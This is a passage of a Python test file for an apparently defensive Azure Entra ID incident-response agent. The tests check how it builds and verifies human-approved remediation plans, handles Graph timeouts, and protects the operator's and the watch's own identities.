    for check in ({"kind": "grant_gone", "client": SP, "grant_id": GRANT}, {"kind": "consent_gone", "client": SP}):
        assert entra_check.check_item(check, g)["state"] == "unreadable"


class _Clock:
    def __init__(self):
        self.t = 1000.0

    def __call__(self):
        return self.t


class _SlowSession:
    """A Graph that waits: each read takes `wait` seconds of the clock, cut at its timeout."""

    def __init__(self, clock, wait, answer):
        self.clock, self.wait, self.answer, self.calls = clock, wait, answer, 0

    def get(self, url, headers=None, params=None, timeout=None, allow_redirects=True):
        import requests
        self.calls += 1
        if self.wait >= timeout[1]:
            self.clock.t += timeout[1]
            raise requests.Timeout()
        self.clock.t += self.wait
        return _Resp(self.answer)


def _queue_time(monkeypatch, wait, answer):
    """How long an identity card holds the queue of its anchor VM (`decide`), on the clock."""
    import time

    from glorfindel import agent
    clock = _Clock()
    monkeypatch.setattr(time, "monotonic", clock)
    session = _SlowSession(clock, wait, answer)
    cred = SimpleNamespace(get_token=lambda scope: SimpleNamespace(token="t"))
    monkeypatch.setattr(graph, "default_reader", lambda: GraphReader(credential=cred, session=session))
    row = entra.prepare_rows([_row("consent")], set())[0]
    sig = {"resource_id": "/subscriptions/s/resourceGroups/rg/providers/Microsoft.Compute/virtualMachines/vm1",
           "severity": "high", "context": {"plane": "identity"},
           "raw_signal": {"detection_source": "azure_entra", "first_result_row": row}}
    start = clock.t
    d = agent._identity_decision({"signal": sig, "dry_run": False})
    assert d["action"] == "" and d["identity_plan"]["graph"]["read"] is False
    return clock.t - start, session.calls


def test_a_mute_graph_holds_the_anchor_vms_queue_one_read_only(monkeypatch):
    elapsed, calls = _queue_time(monkeypatch, wait=60, answer=200)
    assert calls == 1 and elapsed <= 15


def test_a_slow_graph_holds_the_anchor_vms_queue_less_than_25_s(monkeypatch):
    elapsed, calls = _queue_time(monkeypatch, wait=9, answer=503)
    assert elapsed < 25 and elapsed <= entra_plan_budget()


def entra_plan_budget():
    from glorfindel.providers.azure.entra_items import PLAN_BUDGET_S
    return PLAN_BUDGET_S


def test_a_redirection_is_never_followed():
    r, s = _reader(_Resp(302, {}))
    with pytest.raises(Unreadable) as exc:
        r.get(f"/applications/{APP}")
    assert exc.value.kind == "error" and s.redirects is False


# ── Relecture 2 (05/11) : a 404 is never « removed » ──────────────────────────────────────────

def test_a_404_on_a_members_filtered_roles_is_unreadable_never_held(monkeypatch):
    """An unknown member is a 200 and an empty list: a 404 there says nothing of the member."""
    g = FakeGraph()
    monkeypatch.setattr(g, "list", lambda path, params=None, deadline=None: None)
    out = entra_check.check_item({"kind": "role_gone", "member": USER, "role_definition_id": ROLE_DEF,
                                  "eligible": False}, g)
    assert out["state"] == "unreadable"
    assert entra_check.check_item({"kind": "role_gone", "member": USER, "role_definition_id": ROLE_DEF,
                                   "eligible": False}, FakeGraph())["state"] == "held"    # 200, empty: held


def test_a_deleted_application_still_holds_its_federated_credential_for_all_we_know():
    """Deleted, an application is restored for 30 days with its credentials: unreadable, never held."""
    out = entra_check.check_item({"kind": "federated_gone", "id": APP, "fic_id": FIC}, FakeGraph())
    assert out["state"] == "unreadable" and "30 days" in out["why"]


def test_a_deleted_client_still_holds_its_app_role_assignment_for_all_we_know():
    out = entra_check.check_item({"kind": "assignment_gone", "client": SP, "assignment_id": APP_ROLE_ASSIGNMENT},
                                 FakeGraph())
    assert out["state"] == "unreadable" and "30 days" in out["why"]


# ── IR1f (#828) : the bench of 14/11, four real consent cards ─────────────────────────────────
# The operator gave the watch's managed identity its four reads of Graph: four « Add app role
# assignment to service principal », the client in `ClientId`, the target Microsoft Graph's
# principal. E-1: the plan proposed to disable the watch; E-2: the operator, its author, was not
# said protected; E-3: `TimeGenerated` came as a datetime, the hour of the plan was empty.

WATCH = "00000000-0000-0000-0000-0000000000a2"         # the watch's principal (Imladris), a placeholder
_CUTS = ("entra_disable_principal", "entra_disable_user", "entra_revoke_sessions")


def _watch_consent(**extra):
    return _row("consent", **{"EntraOperation": "Add app role assignment to service principal", "TargetId": RES,
                              "TargetName": "Microsoft Graph", "ClientId": WATCH,
                              "Permissions": "Application.Read.All", "AdminConsent": False, **extra})


@pytest.fixture()
def bench(tenant):
    tenant.sps[WATCH] = {"id": WATCH, "appId": WATCH, "displayName": "vm-watch", "accountEnabled": True,
                         "passwordCredentials": [], "keyCredentials": []}
    tenant.app_roles[WATCH] = [{"id": APP_ROLE_ASSIGNMENT, "principalId": WATCH, "resourceId": RES,
                                "appRoleId": APP_ROLE}]
    return tenant


def _operator_named(**env):
    return entra_plan.never_target_protected({"EREGION_OPERATOR_OBJECT_ID": ADMIN, **env})


def _authors_tenant():
    g = FakeGraph()
    g.users[ADMIN] = {"id": ADMIN, "signInSessionsValidFromDateTime": "2026-10-01T00:00:00Z"}
    return g


def test_e1_a_consent_whose_client_is_the_watch_is_marked_glorfindels_and_said():
    """`ClientId` is the watch: the card is Glorfindel's (critical), and it says so."""
    (row,) = entra.prepare_rows([_watch_consent()], {WATCH})
    assert row["GlorfindelManaged"] is True and row["GlorfindelIdentity"] is False
    what, _ = entra.describe(row)
    assert "The client application is Glorfindel's identity, an identity of the defense" in what
    (other,) = entra.prepare_rows([_watch_consent(ClientId=SP)], {WATCH})
    assert other["GlorfindelManaged"] is False                  # another client: never marked by the watch
    (raw,) = entra.prepare_rows([_watch_consent(EntraKind="credential")], {WATCH})
    assert raw["GlorfindelManaged"] is False                    # `ClientId` is a consent's client only


def test_e1_the_watchs_consent_plan_never_disables_it_it_says_what_to_check(bench):
    (row,) = entra.prepare_rows([_watch_consent()], {WATCH})
    plan = _plan(row, bench, protected=_operator_named())
    items = plan["items"]
    assert not any(i["verb"] in _CUTS and i["target"].get("id") == WATCH for i in items)
    assert not any(f"--id {WATCH} --set accountEnabled=false" in (i["command"] or "") for i in items)
    first = items[0]
    assert first["n"] == 1 and first["by"] == "human" and not first["optional"]
    assert first["what"].startswith("Check with the operator that this gesture is theirs")
    assert "identity of the defense" in first["what"] and "cut off the defense" in first["what"]
    # Every other step only if the gesture is not the operator's: never a default step.
    assert items[1:] and all(i["optional"] and i["what"].startswith("If it is not the operator's gesture: ")
                             for i in items[1:])
    assert all(i["by"] == "human" for i in items)
    assert plan["defense"] == "glorfindel"
    assert any("The defense's identity" in x and "Glorfindel" in x for x in plan["protected"])
    assert any("The defense's identity" in s for s in entra_plan.steps_text(plan))
    # Verify: never « held » while the operator has not said it was his gesture.
    bench.app_roles[WATCH] = []
    assert entra_check.verify(plan, bench, now=NOW)["verdict"] == "unreadable"


def test_e1_a_client_never_target_lists_is_never_cut_by_default(tenant):
    """Not marked Glorfindel's, but never_target lists it (a watch, Orodruin): its disabling is
    no default step — a conditional one, a human's, never_target's reason said."""
    plan = _plan(_row("consent"), tenant, protected=_operator_named(EREGION_PROTECTED_IDENTITIES=SP))
    items = plan["items"]
    assert items[0]["what"].startswith("Check with the operator") and not items[0]["optional"]
    cut = next(i for i in items if i["verb"] == "entra_disable_principal")
    assert cut["optional"] and cut["by"] == "human" and cut["what"].startswith("If it is not the operator's gesture")
    assert cut["protected"] and "never_target" in cut["why_human"]
    assert plan["defense"] == "listed" and plan["protected"]
    assert any("By hand: an identity never targeted" in s for s in entra_plan.steps_text(plan))
    # Relecture (r1): « Identité protégée », never « de la défense »; no example of the watch's reads.
    assert plan["protected"][-1].startswith("Protected identity")
    assert "reads of Microsoft Graph" not in items[0]["what"] and "finding is expected" in items[0]["what"]


def test_e1_r1_the_watchs_reads_of_graph_the_example_of_glorfindels_consent_alone(bench, tenant):
    (row,) = entra.prepare_rows([_watch_consent()], {WATCH})
    ask = _plan(row, bench, protected=_operator_named())["items"][0]
    assert "the reads of Microsoft Graph given to the watch" in ask["what"]
    signin = _plan(_row("signin"), tenant, protected=_operator_named(EREGION_PROTECTED_IDENTITIES=SP))
    assert signin["defense"] == "listed"
    assert "lectures de Microsoft Graph" not in signin["items"][0]["what"]


def test_e2_r1_a_listed_principal_adding_itself_a_credential_keeps_its_removal(tenant):
    """Relecture (r1): a service principal never_target lists adds a secret to itself — the classic
    persistence of a stolen credential. Nothing cuts it off, but the secret added is still removed:
    a human's step, never_target's reason said; Verify « not held » while the secret is there."""
    tenant.sps[SP]["passwordCredentials"] = [{"keyId": KEY, "displayName": "ci"}]
    row = _row("credential", ActorName="sp-ci-deploy", ActorId=SP, ActorAppId=APP_ID, TargetName="sp-ci-deploy",
               TargetId=SP, TargetType="ServicePrincipal")
    plan = _plan(row, tenant, protected=_operator_named(EREGION_PROTECTED_IDENTITIES=SP))
    removal = next(i for i in plan["items"] if i["verb"] == "entra_remove_credential")
    assert removal["target"]["id"] == SP and removal["by"] == "human" and not removal["optional"]
    assert removal["command"] == f"az ad sp credential delete --id {SP} --key-id {KEY}"
    assert "never_target" in removal["protected"]
    assert "The author, sp-ci-deploy, is protected" in plan["protected"][0]
    assert entra_check.verify(plan, tenant, now=NOW)["verdict"] == "not_held"
    tenant.sps[SP]["passwordCredentials"] = []
    assert entra_check.verify(plan, tenant, now=NOW)["verdict"] == "held"


def test_e2_r1_a_predicate_without_listed_lists_no_one(tenant):
    """Relecture (r1): a `protected` without `listed` is no list — its reasons said, nothing dropped,
    no step made conditional."""
    plan = _plan(_row("consent"), tenant, protected=lambda oid: "never targeted")
    assert plan["protected"] == [] and plan["defense"] is False
    assert any(i["target"].get("id") == ADMIN for i in plan["items"])
    assert not any(i["optional"] for i in plan["items"] if i["verb"] == "entra_disable_principal")
    assert all(i["why_human"].startswith("never targeted") for i in plan["items"] if i["target"].get("id"))


def test_e1_never_target_unreadable_the_step_stays_its_reason_said(tenant):
    """The list unreadable names no one: nothing is dropped, every verb a human's, the reason in
    the steps — Discord's too."""
    plan = _plan(_row("consent"), tenant, protected=entra_plan.never_target_protected({}))
    cut = next(i for i in plan["items"] if i["verb"] == "entra_disable_principal")
    assert not cut["optional"] and cut["by"] == "human" and "unreadable" in cut["protected"]
    assert plan["defense"] is False and plan["protected"] == []
    assert any("By hand: never_target unreadable" in s for s in entra_plan.steps_text(plan))
    assert entra_plan.never_target_protected({}).listed(SP) is False


def test_e2_an_author_never_target_lists_is_said_protected_and_no_step_aims_at_it(bench):
    """The operator consented: said protected; its sessions are no step of the plan."""
    (row,) = entra.prepare_rows([_watch_consent()], {WATCH})
    plan = _plan(row, bench, protected=_operator_named())
    assert not any(i["target"].get("id") == ADMIN for i in plan["items"])
    assert not any(ADMIN in (i["command"] or "") for i in plan["items"])
    said = " ".join(plan["protected"])
    assert "The author, admin@example.org, is protected" in said and "no step cuts it off" in said
    # A customer's consent by a listed author: the same.
    cust = _plan(_row("consent"), _authors_tenant(), protected=_operator_named())
    assert not any(i["target"].get("id") == ADMIN for i in cust["items"])
    assert cust["defense"] is False and "The author" in cust["protected"][0]
    # Not listed: its sessions stay a step.
    other = _plan(_row("consent"), _authors_tenant(),
                  protected=entra_plan.never_target_protected({"EREGION_OPERATOR_OBJECT_ID": USER}))
    assert any(i["target"].get("id") == ADMIN and i["verb"] == "entra_revoke_sessions" for i in other["items"])


def test_e2_a_roles_author_listed_its_sessions_dropped_the_members_kept(tenant):
    plan = _plan(_row("role"), tenant, protected=_operator_named())
    assert not any(i["target"].get("id") == ADMIN for i in plan["items"])
    member = next(i for i in plan["items"] if i["verb"] == "entra_revoke_sessions")
    assert member["target"]["id"] == USER and not member["optional"]
    assert "The author" in plan["protected"][0]


def test_e2_a_humans_step_on_a_protected_identity_says_never_targets_reason(tenant):
    """`build` applied never_target to the executor's items only: a human's verb on a listed
    identity now says it too (docs/glorfindel.md : « la raison dite »)."""
    plan = _plan(_row("role"), tenant, protected=entra_plan.never_target_protected({}))
    member = next(i for i in plan["items"] if i["verb"] == "entra_revoke_sessions" and i["target"]["id"] == USER)
    assert "unreadable" in member["protected"] and member["why_human"].startswith("never_target unreadable")
    assert "IDI1b" in member["why_human"]


def test_e2_a_signins_principal_is_its_subject_not_an_author(tenant):
    """A sign-in's actor is the principal that signed in: E-2 never drops its steps — listed, its
    disabling stays, a conditional step after the check (E-1)."""
    plan = _plan(_row("signin"), tenant, protected=_operator_named())
    assert plan["protected"] == [] and plan["items"][0]["verb"] == "entra_disable_principal"
    listed = _plan(_row("signin"), tenant, protected=_operator_named(EREGION_PROTECTED_IDENTITIES=SP))
    cut = next(i for i in listed["items"] if i["verb"] == "entra_disable_principal")
    assert cut["target"]["id"] == SP and cut["optional"] and listed["items"][0]["what"].startswith("Check")
    assert not any(x.startswith("The author") for x in listed["protected"])


@pytest.mark.parametrize("at", [datetime(2026, 11, 5, 10, 0, tzinfo=timezone.utc),
                                datetime(2026, 11, 5, 10, 0),               # naive: Log Analytics' UTC
                                "2026-11-05 10:00:00+00:00",                 # its str(), through JSON
                                "2026-11-05 10:00:00",
                                "2026-11-05 12:00:00+02:00",                 # another offset: in UTC
                                datetime(2026, 11, 5, 11, 0, tzinfo=timezone(timedelta(hours=1)))])
def test_e3_time_generated_as_azure_monitor_query_gives_it_reaches_the_plan(tenant, at):
    plan = _plan(_row("role", TimeGenerated=at), tenant)
    assert plan["event_at"] == "2026-11-05T10:00:00Z" and plan["event_at_why"] == ""
    member = next(i for i in plan["items"] if i["verb"] == "entra_revoke_sessions" and i["target"]["id"] == USER)
    assert member["check"]["after"] == "2026-11-05T10:00:00Z"
    review = next(i for i in plan["items"] if i["what"].startswith("Review"))
    assert "datetime(2026-11-05T10:00:00Z)" in review["find"]


def _sessions_of_the_member(out):
    return next(x for x in out["items"] if x["what"].startswith("Revoke the sessions of new-admin"))


def test_e3_the_sessions_check_runs_on_a_real_cards_hour(tenant):
    """The revocation is checked against the event: not held before the gesture, held after."""
    plan = _plan(_row("role", TimeGenerated=datetime(2026, 11, 5, 10, 0, 0, 123456, tzinfo=timezone.utc)), tenant)
    assert plan["event_at"] == "2026-11-05T10:00:00.123456Z"
    tenant.role_assignments.clear()
    before = _sessions_of_the_member(entra_check.verify(plan, tenant, now=NOW))
    assert before["state"] == "not_held" and "before the event" in before["why"]
    tenant.users[USER]["signInSessionsValidFromDateTime"] = "2026-11-05T10:05:00Z"
    assert _sessions_of_the_member(entra_check.verify(plan, tenant, now=NOW))["state"] == "held"


@pytest.mark.parametrize("at", [None, "", "hier", "2026-11-05", "2026-11-05 10:00", "2026-13-05 10:00:00"])
def test_e3_an_hour_absent_or_illegible_is_said_never_taken_for_checked(tenant, at):
    plan = _plan(_row("role", TimeGenerated=at), tenant)
    assert plan["event_at"] == ""
    assert "the event's time is not read" in plan["event_at_why"]
    assert any("The event's time is not read" in s for s in entra_plan.steps_text(plan))
    tenant.role_assignments.clear()
    tenant.users[USER]["signInSessionsValidFromDateTime"] = "2026-11-05T10:05:00Z"
    out = entra_check.verify(plan, tenant, now=NOW)
    assert _sessions_of_the_member(out)["state"] == "unreadable" and out["verdict"] != "held"


def test_e3_a_plan_without_sessions_says_nothing_of_the_hour(tenant):
    plan = _plan(_row("credential", TimeGenerated=None), tenant)
    assert plan["event_at"] == "" and plan["event_at_why"] == ""


def test_ir1f_nothing_glorfindel_does_alone_changes(bench, monkeypatch):
    """The watch's consent, through `decide`'s identity path: no action, no model, an escalation —
    the plan a proposal to the human."""
    from glorfindel import agent
    (row,) = entra.prepare_rows([_watch_consent(TimeGenerated=datetime(2026, 11, 14, 10, 0, tzinfo=timezone.utc))],
                                {WATCH})
    monkeypatch.setattr(graph, "default_reader", lambda: bench)
    monkeypatch.setenv("EREGION_OPERATOR_OBJECT_ID", ADMIN)
    sig = {"signal_id": "s-1", "resource_id": "vm", "severity": "critical", "ttp": "T1528",
           "context": {"plane": "identity"},
           "raw_signal": {"detection_source": "azure_entra", "first_result_row": row}}
    state = agent._identity_decision({"signal": sig, "dry_run": False, "outcome": None})
    assert state["action"] == "" and state["escalate"] is True and state["llm_usage"] is None
    plan = state["identity_plan"]
    assert plan["event_at"] == "2026-11-14T10:00:00Z" and plan["defense"] == "glorfindel"
    assert not any(i["verb"] in _CUTS for i in plan["items"] if i["target"].get("id") in (WATCH, ADMIN))
    assert "identity of the defense" in state["escalation_reason"]
